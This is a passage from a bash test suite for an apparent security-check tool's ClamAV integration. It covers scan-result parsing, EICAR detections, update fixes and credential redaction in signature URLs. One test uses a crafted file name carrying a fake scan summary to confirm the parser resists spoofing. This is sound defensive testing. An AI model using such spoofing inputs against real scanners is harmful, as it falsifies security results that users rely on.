        [[ ${#F_SEV[@]} -eq 0 && "${CHECK_SKIPPED[check_deep_malware]:-}" == "ClamAV stopped with an error before it scanned the folders of $U ("*")" \
           && "${CHECK_SKIPPED[check_deep_malware]}" == *"$(grep -m 1 -E "^ERROR:|^LibClamAV Error: Can't create" <<< "$SCAN_OUT")"* && "${CHECK_NOTE[check_deep_malware]:-}" != *"nothing found"* ]] \
           || { giveup=0; echo "not reported as stopped: ${SCAN_OUT%%$'\n'*} -> ${CHECK_SKIPPED[check_deep_malware]:-} / ${CHECK_NOTE[check_deep_malware]:-}"; }
    done
    [[ $giveup -eq 1 ]] && echo "clamscan-error-is-not-nothing-found"
    # An engine error on one file, without "ERROR:": the scan went on; nothing found, and ClamAV's words.
    SCAN_OUT=$'LibClamAV Error: cli_scanxz: decompress error: 2\n'"$(clam_sum 50 1)"; SCAN_RC=2; case_
    [[ -z "${CHECK_SKIPPED[check_deep_malware]:-}" && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 50 file(s) in: "*"(1 file(s) could not be read or scanned and were left out; ClamAV said: LibClamAV Error: cli_scanxz: decompress error: 2)" ]] && echo "one-file-error-is-counted-not-a-stop"
    # No summary: the scanner did not start (ClamTk's "flatpak run" failing, exit 1) or did not finish - never "nothing found", never a hit.
    FLATPAKS="com.gitlab.davem.ClamTk"; HAVE=""; SCAN_OUT=$'bwrap: execvp clamscan: No such file or directory\n'; SCAN_RC=1; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_SKIPPED[check_deep_malware]:-}" == "the scan did not finish: ClamAV gave no summary (exit 1: bwrap: execvp clamscan: No such file or directory)" \
       && "${CHECK_NOTE[check_deep_malware]:-}" != *"nothing found"* ]] && echo "no-summary-is-not-nothing-found"
    FLATPAKS=""; HAVE="clamscan freshclam"; SCAN_OUT=""; SCAN_RC=0; case_
    [[ "${CHECK_SKIPPED[check_deep_malware]:-}" == "the scan did not finish: ClamAV gave no summary (exit 0)" ]] && echo "empty-output-is-not-nothing-found"
    # Exit 2 and not one file scanned: nothing could be read.
    SCAN_OUT="$(clam_sum 0)"; SCAN_RC=2; case_
    [[ "${CHECK_SKIPPED[check_deep_malware]:-}" == "ClamAV could not read any file in $UH, "* ]] && echo "no-file-scanned-is-a-skip"
    # A hit in the summary (or exit 1 from a finished scan) without a line that names it: a finding, never "nothing found".
    SCAN_OUT="$(clam_sum 9 0 2)"; SCAN_RC=1; case_
    [[ "${F_SEV[0]:-}" == high && "${F_TITLE[0]}" == "ClamAV found 2 infected file(s)" && "${F_MANUAL[0]}" == "Run the check again, or scan these folders with ClamUI or ClamTk"*"$UH, "* ]] && echo "unlisted-hit-is-a-finding"
    # Without the list nothing tells these files from others found later
    # (a count or the report's hash would hide a new hit): it has no item
    # and cannot be marked Expected - not offered, and marking it does
    # nothing.
    d3="${F_DETAIL[0]:-}"; n3="${F_NOEXP[0]:-}"; k3="${F_KEYX[0]:-}"
    (
        KS="$W/clam-exp"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""; CHECKS_RAN=0
        ui_msg() { :; }; ui_error() { :; }; log() { :; }; write_reports() { :; }
        exp_case() {
            F_EXP_PREV=(); F_EXP_FROM=(); F_EXP_DATE=(); F_EXP_ITEMS=(); F_EXP_FEATS=(); F_EXP_NOTE=(); CHECK_STATUS=()
            case_; CHECK_STATUS["check_deep_malware"]=fail; kept_load; kept_apply
        }
        SCAN_OUT="$(clam_sum 9 0 2)"; SCAN_RC=1; exp_case
        c0=$(_keep_candidates); _expectable 0 && e0=1
        expected_change add 0 || true
        exp_case
        [[ "$n3" == 1 && -z "$k3" && "$d3" == *"it cannot be marked Expected"* && -z "$c0" && -z "${e0:-}" \
           && "${F_STATE[0]:-}" == open && "${F_NOEXP[0]:-}" == 1 ]] && ! grep -q check_deep_malware "$KS/expected" 2>/dev/null \
            && echo "unlisted-hit-not-expectable"
    )
    # An engine error at exit 0 is shown with the note.
    SCAN_OUT=$'LibClamAV Error: cli_html_normalise: odd\n'"$(clam_sum 3)"; SCAN_RC=0; case_
    [[ "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 3 file(s) in: "*" - nothing found (ClamAV said: LibClamAV Error: cli_html_normalise: odd)" ]] && echo "engine-error-shown-at-exit-0"
    # A hit from one account's scan while another's gave no summary: the hit, and a note.
    REGULAR_USERS=("$U" "${U}2"); SCAN_OUT="$UH/Downloads/x.exe: Win.Test.EICAR_HDB-1 FOUND"$'\n'"$(clam_sum 5 0 1)"; SCAN_RC=1
    SCAN_OUT2=$'bwrap: execvp clamscan: No such file or directory\n'; SCAN_RC2=1; case_; SCAN_OUT2=""
    [[ "${F_TITLE[0]:-}" == "ClamAV found 1 infected file(s)" && "${CHECK_NOTE[check_deep_malware]:-}" == *"did not finish (no summary from ClamAV)"* ]] && echo "hit-without-summary-noted"
    REGULAR_USERS=("$U")
    # A hit and a scan that gave up: the hit is reported, with a note that other files may not have been scanned.
    # (One clamscan exits 1 when it found something, also after an error.)
    SCAN_OUT="$UH/Downloads/x.exe: Win.Test.EICAR_HDB-1 FOUND"$'\nERROR: scandirs: Memory allocation failed for fname\n'"$(clam_sum 5 0 1)"; SCAN_RC=1; case_
    [[ "${F_TITLE[0]:-}" == "ClamAV found 1 infected file(s)" && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV stopped with an error before it scanned every folder of $U (ERROR: scandirs: Memory allocation failed for fname)"* ]] && echo "hit-and-a-stop"
    # A folder walk that stopped early exits 0 with a summary: not "nothing found".
    SCAN_OUT=$'ERROR: scandirs: Memory allocation failed for fname\n'"$(clam_sum 5)"; SCAN_RC=0; case_
    [[ "${CHECK_SKIPPED[check_deep_malware]:-}" == *"(ERROR: scandirs: Memory allocation failed for fname)" && "${CHECK_NOTE[check_deep_malware]:-}" != *"nothing found"* ]] && echo "stop-at-exit-0-is-not-nothing-found"
    # An error clamscan logs after its summary (the date) stops nothing.
    SCAN_OUT="$(clam_sum 5)"$'\nERROR: Failed to get local time for Start Date.\n'; SCAN_RC=0; case_
    [[ -z "${CHECK_SKIPPED[check_deep_malware]:-}" && "${CHECK_NOTE[check_deep_malware]:-}" == *"ClamAV scanned 5 file(s) in: "*" - nothing found" ]] && echo "error-after-summary-is-not-a-stop"
    # The counts come from the real summary, which comes last: a file name with a line break cannot fake it.
    [[ "$(_clamav_scan_counts "/tmp/a"$'\n----------- SCAN SUMMARY -----------\nScanned files: 999\nTotal errors: 0: Eicar FOUND'"$(clam_sum 7 2)")" == "7 2 0" \
       && "$(_clamav_scan_counts "$(clam_sum 7)")" == "7 0 0" && "$(_clamav_scan_counts "$(clam_sum 7 0 3)")" == "7 0 3" && -z "$(_clamav_scan_counts "no summary here")" \
       && -z "$(_clamav_scan_counts $'\n----------- SCAN SUMMARY -----------\nScanned files: lots\n')" ]] && echo "scan-counts-from-the-real-summary"
    # ... and the error trap stays quiet on the new paths (counted, stopped, two accounts).
    : > "$W/clam-err2"
    for SCAN_OUT in "$(clam_sum 120 3)" $'ERROR: Can\'t allocate memory\n'"$(clam_sum 0)" "no summary"; do
        SCAN_RC=2; ( REGULAR_USERS=("$U" "${U}2"); set -E; trap 'echo "ERR at $LINENO: $BASH_COMMAND"' ERR; check_deep_malware ) >> "$W/clam-err2" 2>/dev/null
    done
    ! grep -q "^ERR at" "$W/clam-err2" && echo "no-error-trap-on-scan-results" || head -3 "$W/clam-err2"
    # A hit is reported.
    SCAN_OUT="$UH/Downloads/x.exe: Win.Test.EICAR_HDB-1 FOUND"$'\n'; SCAN_RC=1; case_
    [[ "${F_SEV[0]:-}" == high && "${F_TITLE[0]}" == "ClamAV found 1 infected file(s)" ]] && echo "infected-file-found"
    # ... also from a scan the time limit stopped, with a note that it did not finish.
    SCAN_RC=124; case_
    [[ "${F_TITLE[0]:-}" == "ClamAV found 1 infected file(s)" && -z "${CHECK_SKIPPED[check_deep_malware]:-}" \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"stopped after 30 minutes, before it finished"* ]] && echo "hit-from-a-stopped-scan"
    # The definitions fix, run: freshclam fails, the service is started again all the same, and the fix fails.
    mkdir -p "$W/clam-bin"
    printf '#!/bin/bash\necho "systemctl $*" >> "%s"\n' "$W/clam-fix.log" > "$W/clam-bin/systemctl"
    printf '#!/bin/bash\necho freshclam >> "%s"; exit 17\n' "$W/clam-fix.log" > "$W/clam-bin/freshclam"
    chmod 755 "$W/clam-bin/systemctl" "$W/clam-bin/freshclam"
    apply_change() { printf '%s\n' "$1" > "$W/clam-fix.sh"; printf '%s\n' "$2" > "$W/clam-fix.undo"; return 0; }
    fixrun() { : > "$W/clam-fix.log"; fix_clamav_defs "$1"; PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$W/clam-fix.sh"; }
    fixrun enabled; rc=$?
    [[ $rc -eq 17 && "$(tr '\n' '|' < "$W/clam-fix.log")" == "systemctl stop clamav-freshclam.service|freshclam|systemctl start clamav-freshclam.service|" \
       && "$(cat "$W/clam-fix.undo")" == "systemctl start clamav-freshclam.service" ]] && echo "failed-download-restarts-the-service"
    fixrun disabled; rc=$?
    [[ $rc -eq 17 && "$(tr '\n' '|' < "$W/clam-fix.log")" == *"freshclam|systemctl enable --now clamav-freshclam.service|" && "$(cat "$W/clam-fix.undo")" == "systemctl disable --now clamav-freshclam.service" ]] && echo "failed-download-still-turns-updates-on"
    fixrun masked-runtime; rc=$?
    [[ $rc -eq 17 && "$(tr '\n' '|' < "$W/clam-fix.log")" == "systemctl stop clamav-freshclam.service|freshclam|systemctl unmask --runtime clamav-freshclam.service|systemctl enable --now clamav-freshclam.service|" \
       && "$(tr '\n' '|' < "$W/clam-fix.undo")" == "systemctl disable --now clamav-freshclam.service|systemctl mask --runtime clamav-freshclam.service|" ]] && echo "runtime-mask-fix-and-undo"
    fixrun enabled-runtime
    [[ "$(tr '\n' '|' < "$W/clam-fix.undo")" == "systemctl disable clamav-freshclam.service|systemctl enable --runtime clamav-freshclam.service|" ]] && echo "runtime-enable-undo-restores-it"
    # A service that does not start: the download's failure is kept; after a good download the start's failure is the fix's.
    printf '#!/bin/bash\necho "systemctl $*" >> "%s"; [[ $1 == start ]] && exit 3; exit 0\n' "$W/clam-fix.log" > "$W/clam-bin/systemctl"
    fixrun enabled; rc=$?
    [[ $rc -eq 17 && "$(tr '\n' '|' < "$W/clam-fix.log")" == *"systemctl start clamav-freshclam.service|" ]] && echo "start-failure-keeps-the-download-status"
    printf '#!/bin/bash\necho freshclam >> "%s"\n' "$W/clam-fix.log" > "$W/clam-bin/freshclam"
    fixrun enabled; rc=$?
    [[ $rc -eq 3 ]] && echo "start-failure-fails-the-fix"
    fixrun not-found; rc=$?
    [[ $rc -eq 0 && "$(tr '\n' '|' < "$W/clam-fix.log")" == "freshclam|" ]] && echo "no-service-only-downloads"
    # DatabaseDirectory from freshclam.conf is where the definitions are looked for.
    mkdir -p "$CR/srv/quoted"; printf 'DatabaseDirectory "/srv/quoted"\n' > "$CR/etc/freshclam.conf"
    [[ "$(_clamav_db_dir)" == /srv/quoted ]] && echo "quoted-database-directory"
    # Files there are deleted as root: a link, ".." in the path, a missing
    # folder or one another account owns is not taken (ClamAV's default is).
    mkdir -p "$CR/srv/userdefs" "$CR/srv/real"; chown "$U" "$CR/srv/userdefs"; ln -sfn real "$CR/srv/linked"
    dd=""
    for x in /srv/linked /srv/quoted/../real /srv/userdefs /srv/missing; do
        printf 'DatabaseDirectory %s\n' "$x" > "$CR/etc/freshclam.conf"; dd+="$(_clamav_db_dir) "
    done
    printf 'DatabaseDirectory /srv/real/\n' > "$CR/etc/freshclam.conf"
    [[ "$dd" == "/var/lib/clamav /var/lib/clamav /var/lib/clamav /var/lib/clamav " && "$(_clamav_db_dir)" == /srv/real ]] && echo "database-directory-checked"
    # ... nor a folder of root's that others may write (sticky, as /tmp),
    # nor one of root's (0755) below a folder others may write.
    mkdir -p "$CR/srv/sticky" "$CR/srv/openup/defs"; chmod 1777 "$CR/srv/sticky"; chmod 777 "$CR/srv/openup"; chmod 755 "$CR/srv/openup/defs"
    dd=""
    for x in /srv/sticky /srv/openup/defs; do
        printf 'DatabaseDirectory %s\n' "$x" > "$CR/etc/freshclam.conf"; dd+="$(_clamav_db_dir) "
    done
    chmod 755 "$CR/srv/openup"; printf 'DatabaseDirectory /srv/openup/defs\n' > "$CR/etc/freshclam.conf"
    [[ "$dd" == "/var/lib/clamav /var/lib/clamav " && "$(_clamav_db_dir)" == /srv/openup/defs ]] && echo "database-directory-every-folder-above"
    mkdir -p "$CR/srv/defs"; printf 'DatabaseDirectory /srv/defs\n' > "$CR/etc/freshclam.conf"; SCAN_OUT="$(clam_sum 10)"; SCAN_RC=0; defs 0; case_
    [[ "$(_clamav_db_dir)" == /srv/defs && "${F_TITLE[0]:-}" == "ClamAV has no virus definitions" && "${F_DETAIL[0]}" == *"/srv/defs"* ]] && echo "database-directory-from-freshclam-conf"
    # ... and clamscan, which does not read freshclam.conf, is told to use them.
    echo x > "$CR/srv/defs/main.cvd"; echo x > "$CR/srv/defs/daily.cvd"; case_
    [[ ${#F_SEV[@]} -eq 0 ]] && grep -q -- " --database=/srv/defs " "$W/clam-scans" && echo "scan-uses-the-database-directory"
    # The layering fix records that it needs a restart.
    apply_change() { printf '%s' "$4" > "$W/clam-reboot"; return 0; }
    fix_clamav_install clamav clamav-freshclam
    [[ -n "$(cat "$W/clam-reboot")" ]] && echo "layering-records-the-restart"

    # Extra signature sources (DatabaseCustomURL).
    DEAD="https://urlhaus.example/downloads/urlhaus.ndb"; OK2="http://sigs.example/shell.ldb"
    KEYED="https://api.example/v2/files/exports/SECRETKEY123/urlhaus_clamav.ndb"
    printf 'DatabaseMirror database.clamav.net\nDatabaseCustomURL %s\n  DatabaseCustomURL %s\nDatabaseCustomURL %s\nExtraDatabase foo\nExtraDatabase a;b\nExtraDatabase SafeBrowsing\n' "$DEAD" "$OK2" "$KEYED" > "$CR/etc/freshclam.conf"
    defs 0; HAVE="clamscan freshclam"; SVC=enabled; SCAN_OUT="$(clam_sum 10)"; SCAN_RC=0
    FCLOG="WARNING: downloadFile: Unexpected response (410) from ${DEAD}
ERROR: Can't download urlhaus.ndb from ${DEAD}
Update failed for custom database URL: ${DEAD}
ERROR: Update failed."
    _clamav_fc_log() { printf '%s\n' "$FCLOG"; }
    # The definitions are looked for in /var/lib/clamav again (freshclam.conf no longer moves them).
    case_
    [[ "${F_SEV[0]:-}" == low && "${F_TITLE[0]}" == "freshclam cannot download 1 extra signature source(s)" \
       && "${F_FIX[0]}" == "fix_clamav_custom_off $(printf '%q' "$DEAD")" && "${F_DETAIL[0]}" == *"urlhaus.example/…/urlhaus.ndb (HTTP 410)"* \
       && "${F_DETAIL[0]}" == *"listed after it, are no longer updated"*"sigs.example/shell.ldb, api.example/…/urlhaus_clamav.ndb"* \
       && "${F_DETAIL[0]}${F_MANUAL[0]}${F_NOW[0]}${F_AFTER[0]}" != *SECRETKEY123* && -z "$(bash -n <<< "${F_MANUAL[0]}" 2>&1)" \
       && "$(scans)" -eq 1 ]] && echo "failing-extra-source-found"
    # A later download of it that worked clears the failure.
    FCLOG+=$'\nurlhaus.ndb updated (version: custom database, sigs: 12)'; echo x > "$CR/var/lib/clamav/urlhaus.ndb"; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"not in /var/lib/clamav yet: sigs.example/shell.ldb, api.example/…/urlhaus_clamav.ndb"* ]] && echo "later-success-clears-and-missing-is-a-note"
    # No failure in the log, nothing missing: nothing to say.
    echo x > "$CR/var/lib/clamav/shell.ldb"; echo x > "$CR/var/lib/clamav/urlhaus_clamav.ndb"; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" != *"Extra signature"* ]] && echo "extra-sources-all-there"
    # The definitions fix updates only the official sets (and ExtraDatabase names that are names).
    [[ "$(_freshclam_cmd)" == "freshclam --update-db=main --update-db=daily --update-db=bytecode --update-db=safebrowsing" ]] && echo "definitions-fix-only-official-sets"
    cp "$CR/etc/freshclam.conf" "$W/clam-conf.keep"; printf 'Bytecode no\nExcludeDatabase Daily\nExtraDatabase valhalla\n' >> "$CR/etc/freshclam.conf"
    [[ "$(_freshclam_cmd)" == "freshclam --update-db=main --update-db=safebrowsing --update-db=valhalla" ]] && echo "definitions-fix-follows-exclusions"
    cp "$W/clam-conf.keep" "$CR/etc/freshclam.conf"
    # A failure that may pass (one busy answer) is a note, with what freshclam did not reach.
    rm -f "$CR/var/lib/clamav/urlhaus.ndb"
    FCLOG="WARNING: downloadFile: Unexpected response (503) from ${DEAD}
ERROR: Can't download urlhaus.ndb from ${DEAD}
Update failed for custom database URL: ${DEAD}"; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"could not download urlhaus.example/…/urlhaus.ndb (HTTP 503); it may work next time. freshclam stopped there, so these were not updated: sigs.example/shell.ldb, api.example/…/urlhaus_clamav.ndb."* ]] && echo "passing-failure-is-a-note"
    # No connection in two updates, never worked: not coming back. Worked before: may pass.
    CONN="ERROR: Download failed (7) ERROR:  Message: Could not connect to server
ERROR: Can't download urlhaus.ndb from ${DEAD}
Update failed for custom database URL: ${DEAD}"
    RUN="ClamAV update process started at Sat Nov 21 00:13:55 2026"
    FCLOG="${RUN}"$'\n'"${CONN}"$'\n'"${RUN}"$'\n'"${CONN}"; case_
    [[ "${F_DETAIL[0]:-}" == *"urlhaus.example/…/urlhaus.ndb (download failed)"* && "${F_FIX[0]}" == fix_clamav_custom_off* ]] && echo "connection-failure-twice-is-a-finding"
    FCLOG="urlhaus.ndb updated (version: custom database, sigs: 3)"$'\n'"${RUN}"$'\n'"${CONN}"$'\n'"${RUN}"$'\n'"${CONN}"; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"(download failed); it may work next time"* ]] && echo "worked-before-is-a-note"
    # One address that starts another's is not blamed for the other's failure.
    P1="https://p.example/db/x.ndb"; P2="https://p.example/db/x.ndb.old"
    printf 'DatabaseCustomURL %s\nDatabaseCustomURL %s\n' "$P1" "$P2" > "$CR/etc/freshclam.conf"
    FCLOG="WARNING: downloadFile: file not found: ${P2}
ERROR: Can't download x.ndb.old from ${P2}
Update failed for custom database URL: ${P2}"; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_custom_off $(printf '%q' "$P2")" && "${F_DETAIL[0]}" == *"x.ndb.old (HTTP 404)"* ]] && echo "prefix-address-not-blamed"
    # As freshclam words a refusal (403): two updates are needed, one is a note.
    printf 'DatabaseCustomURL %s\nDatabaseCustomURL %s\n' "$P1" "$P2" > "$CR/etc/freshclam.conf"
    F403="WARNING: Can't download x.ndb.old from ${P2}
WARNING: FreshClam received error code 403 from the ClamAV Content Delivery Network (CDN).
WARNING: You are on cool-down until after: 2026-11-21 02:00:00"
    FCLOG="${RUN}"$'\n'"${F403}"; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"x.ndb.old (HTTP 403); it may work next time"* ]] && echo "refusal-once-is-a-note"
    FCLOG="${RUN}"$'\n'"${F403}"$'\n'"${RUN}"$'\n'"${F403}"; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_custom_off $(printf '%q' "$P2")" ]] && echo "refusal-in-two-updates-is-a-finding"
    # A rate limit (429) is never "gone"; something that is not a database is, after two updates.
    F429="${F403//403/429}"; FCLOG="${RUN}"$'\n'"${F429}"$'\n'"${RUN}"$'\n'"${F429}"; case_
    [[ ${#F_SEV[@]} -eq 0 && "${CHECK_NOTE[check_deep_malware]:-}" == *"(HTTP 429); it may work next time"* ]] && echo "rate-limit-is-a-note"
    # freshclam goes on after a rate limit: the source after it is not said to be left out.
    printf 'DatabaseCustomURL %s\nDatabaseCustomURL https://later.example/after.hdb\n' "$P2" > "$CR/etc/freshclam.conf"; case_
    [[ "${CHECK_NOTE[check_deep_malware]:-}" == *"(HTTP 429); it may work next time."* && "${CHECK_NOTE[check_deep_malware]:-}" != *"stopped there"* ]] && echo "rate-limit-stops-nothing"
    printf 'DatabaseCustomURL %s\nDatabaseCustomURL %s\n' "$P1" "$P2" > "$CR/etc/freshclam.conf"
    NOTDB="Unexpected error when attempting to update from custom database URL: ${P2}"
    FCLOG="${RUN}"$'\n'"${NOTDB}"$'\n'"${RUN}"$'\n'"${NOTDB}"; case_
    [[ "${F_DETAIL[0]:-}" == *"x.ndb.old (not a database)"* ]] && echo "not-a-database-in-two-updates"
    # ... but not when its file is there: it worked before.
    echo x > "$CR/var/lib/clamav/x.ndb.old"; case_
    [[ ${#F_SEV[@]} -eq 0 ]] && echo "file-there-means-it-worked"; rm -f "$CR/var/lib/clamav/x.ndb.old"
    # A time stamp in front of the lines (LogTime yes).
    FCLOG="WARNING: Sat Nov 21 00:52:05 2026 -> downloadFile: Unexpected response (410) from ${P2}"; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_custom_off $(printf '%q' "$P2")" ]] && echo "logtime-failure-counts"
    FCLOG+=$'\n'"Sat Nov 21 01:52:05 2026 -> x.ndb.old updated (version: custom database, sigs: 4)"; case_
    [[ ${#F_SEV[@]} -eq 0 ]] && echo "logtime-success-clears"
    # An official set's line does not clear a source whose file has the same name.
    printf 'DatabaseCustomURL https://o.example/x/daily.cld\n' > "$CR/etc/freshclam.conf"
    FCLOG="WARNING: downloadFile: Unexpected response (410) from https://o.example/x/daily.cld"$'\n'"daily.cld database is up-to-date (version: 28189, sigs: 355874, f-level: 90, builder: x)"; case_
    [[ ${#F_SEV[@]} -eq 1 ]] && echo "official-line-clears-no-source"
    # "The others are updated again" only when no earlier source still fails.
    printf 'DatabaseCustomURL https://a.example/a.ndb\nDatabaseCustomURL https://b.example/b.ndb\nDatabaseCustomURL https://c.example/c.ndb\n' > "$CR/etc/freshclam.conf"
    FCLOG="WARNING: downloadFile: Unexpected response (503) from https://a.example/a.ndb
WARNING: downloadFile: Unexpected response (410) from https://b.example/b.ndb"; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_custom_off https://b.example/b.ndb" && "${F_AFTER[0]}" != *"updated again"* ]] && echo "no-promise-while-an-earlier-source-fails"
    # Only sources listed after the failing one are "no longer updated"; an earlier missing one is a note.
    printf 'DatabaseCustomURL https://n.example/new.ndb\nDatabaseCustomURL https://b.example/bad.ndb\nDatabaseCustomURL https://l.example/later.ndb\nDatabaseCustomURL "https://z.example/z.ndb"\n' > "$CR/etc/freshclam.conf"
    echo x > "$CR/var/lib/clamav/later.ndb"
    FCLOG="WARNING: downloadFile: Unexpected response (410) from https://b.example/bad.ndb"; case_
    [[ "${F_DETAIL[0]:-}" == *"no longer updated:"$'\n'"l.example/later.ndb, z.example/z.ndb"* && "${F_DETAIL[0]}" != *new.ndb* \
       && "${CHECK_NOTE[check_deep_malware]:-}" == *"not in /var/lib/clamav yet: n.example/new.ndb "* ]] && echo "only-later-sources-are-blocked"
    # A user name and password, and a quoted address.
    [[ "$(_clamav_url_label "https://api:SECRET@sigs.example/db.ndb")" == "sigs.example/db.ndb" && "$(_clamav_url_label "https://SECRET@api.example/v1/x/db.ndb")" == "api.example/…/db.ndb" \
       && "$(_clamav_custom_file "https://q.example/a/q.ndb?key=SECRET")" == "q.ndb?key=SECRET" && "$(_clamav_url_label "https://q.example/a/q.ndb?key=SECRET")" == "q.example/…/q.ndb" \
       && "$(_clamav_custom_file "https://q.example/a/f.hdb#frag")" == "f.hdb#frag" \
       && "$(_clamav_custom_urls | tail -n 1)" == "https://z.example/z.ndb" ]] && echo "labels-without-credentials-and-quotes"
    # The fix, run on a copy of a freshclam.conf: only the failing line gets a #, the rest stays; undo puts it back.
    STATE_DIR="$W/clam-state"; RUN_ID=t5b; CURRENT_FINDING=0
    CF="$RW/clam-fc.conf"; printf '# a comment\nDatabaseCustomURL %s\n  DatabaseCustomURL %s\nDatabaseCustomURL %sX\nDatabaseCustomURL %s\nDatabaseCustomURL "%s"\r\n\n\n' "$DEAD" "$DEAD" "$DEAD" "$OK2" "$DEAD" > "$CF"; cp "$CF" "$CF.orig"
    apply_change() { printf '%s\n' "$1" > "$W/clam-fix.sh"; printf '%s\n' "$2" > "$W/clam-fix.undo"; return 0; }
    printf '#!/bin/bash\necho "systemctl $*" >> "%s"\n' "$W/clam-fix.log" > "$W/clam-bin/systemctl"
    fix_clamav_custom_off "$DEAD"; : > "$W/clam-fix.log"
    sed -i "s|/etc/freshclam.conf|$CF|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
    mkdir -p "$STATE_DIR/backups/$RUN_ID/f0$(dirname "$CF")"   # the backup's folder, for the file's new place
    PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 0 && "$(sed -n 2p "$CF")" == "# Turned off by Security Check (it could not be downloaded): DatabaseCustomURL ${DEAD}" \
       && "$(sed -n 3p "$CF")" == "# Turned off by Security Check (it could not be downloaded):   DatabaseCustomURL ${DEAD}" \
       && "$(sed -n 4p "$CF")" == "DatabaseCustomURL ${DEAD}X" && "$(sed -n 5p "$CF")" == "DatabaseCustomURL ${OK2}" && "$(sed -n 1p "$CF")" == "# a comment" \
       && "$(sed -n 6p "$CF")" == "# Turned off by Security Check (it could not be downloaded): DatabaseCustomURL \"${DEAD}\""$'\r' \
       && "$(wc -l < "$CF")" -eq "$(wc -l < "$CF.orig")" && "$(tail -c 2 "$CF" | od -An -tx1 | tr -d ' ')" == 0a0a \
       && "$(cat "$W/clam-fix.log")" == "systemctl try-restart clamav-freshclam.service" ]] && echo "extra-source-fix-comments-only-that-line"
    PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$W/clam-fix.undo"
    cmp -s "$CF" "$CF.orig" && echo "extra-source-fix-undo"
    # Nothing left to turn off: the fix fails and the file stays as it was.
    printf 'DatabaseCustomURL %s\n' "$OK2" > "$CF"; cp "$CF" "$CF.orig"
    PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$W/clam-fix.sh"; rc=$?
    [[ $rc -ne 0 ]] && cmp -s "$CF" "$CF.orig" && ! compgen -G "$RW/clam-fc.conf.??????" > /dev/null && echo "extra-source-fix-fails-when-nothing-matches"
    # A service that does not restart: the file is changed all the same, and the fix succeeds.
    printf 'DatabaseCustomURL %s\n' "$DEAD" > "$CF"
    printf '#!/bin/bash\necho "systemctl $*" >> "%s"; exit 1\n' "$W/clam-fix.log" > "$W/clam-bin/systemctl"
    PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$W/clam-fix.sh" > "$W/clam-fix.out" 2>&1; rc=$?
    [[ $rc -eq 0 && "$(cat "$CF")" == "# Turned off by Security Check"* ]] && grep -q "did not restart" "$W/clam-fix.out" && echo "restart-failure-keeps-the-change"
    PATH="$W/clam-bin:$PATH" bash -c 'set -euo pipefail; source "$1"' _ "$W/clam-fix.undo" > /dev/null 2>&1 && echo "undo-restart-failure-keeps-the-restore"
    # ClamUI's setup: clamd, its helper, the extra signatures (Settings).
    RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[]}]}'
    printf 'DatabaseMirror database.clamav.net\n' > "$CR/etc/freshclam.conf"
    FCLOG=""; SCAN_OUT="$(clam_sum 10)"; SCAN_RC=0; SVC=enabled; defs 0
    CV=0.6.2; HV=""; CLAMD_SVC=disabled; CLAMD_ACTIVE=0; REACH=1; FAKEGRP=""
    # ClamUI's version comes from the system's Flatpak installation only, never an account's.
    flatpak() { [[ "$1" == --system ]] && printf 'Ref: app/x\n     Version: 0.6.3\n'; [[ " $* " == *" --user "* ]] && printf 'Version: 9.9.9\n'; return 0; }
    v1=$(_clamui_version); flatpak() { [[ " $* " == *" --user "* ]] && printf 'Version: 9.9.9\n'; return 1; }; v2=$(_clamui_version)
    [[ "$v1" == 0.6.3 && -z "$v2" ]] && echo "clamui-version-from-the-system-only"
    unset -f flatpak
    _clamui_version() { printf '%s' "$CV"; }
    stat() { if [[ -n "$FAKEGRP" && "${*: -1}" == "$CR/run/clamd.scan" ]]; then echo "$FAKEGRP"; else command stat "$@"; fi; }
    _clamui_arch() { printf 'x86_64'; }
    _clamui_helper_rpm() { [[ -n "$HV" ]] && printf '%s clamui-privileged-helper-%s-1.x86_64' "$HV" "$HV"; return 0; }
    _unit_state() { case "$1" in clamd@scan.service) printf '%s' "$CLAMD_SVC" ;; clamav-clamonacc.service) printf 'disabled' ;; *) printf '%s' "$SVC" ;; esac; }
    _unit_active() { [[ "$1" == clamd@scan.service && "$CLAMD_ACTIVE" -eq 1 ]]; }
    _as_user() {
        local who="$1"; shift
        case "$1" in
            xdg-user-dir) printf '%s' "$UH" ;;
            test) [[ -n "$REACH" ]] ;;
            clamscan|clamdscan|flatpak) [[ "$1" != flatpak || "${2:-}" == run ]] || return 1
                     printf '%s %s%s\n' "$who" "${_AS_USER_SECS:+timeout ${_AS_USER_SECS} }" "$*" >> "$W/clam-scans"; printf '%s' "$SCAN_OUT"; return "$SCAN_RC" ;;
        esac
    }
    # fi_ TITLE — the index of the first finding whose title starts with TITLE (99: none).
    fi_() { local i; for i in "${!F_TITLE[@]}"; do [[ "${F_TITLE[i]}" == "$1"* ]] && { echo "$i"; return 0; }; done; echo 99; }
    # ClamUI with the system's clamscan and freshclam, without clamd: clamd alone is offered, and the helper.
    FLATPAKS="io.github.linx_systems.ClamUI"; HAVE="clamscan freshclam"; case_
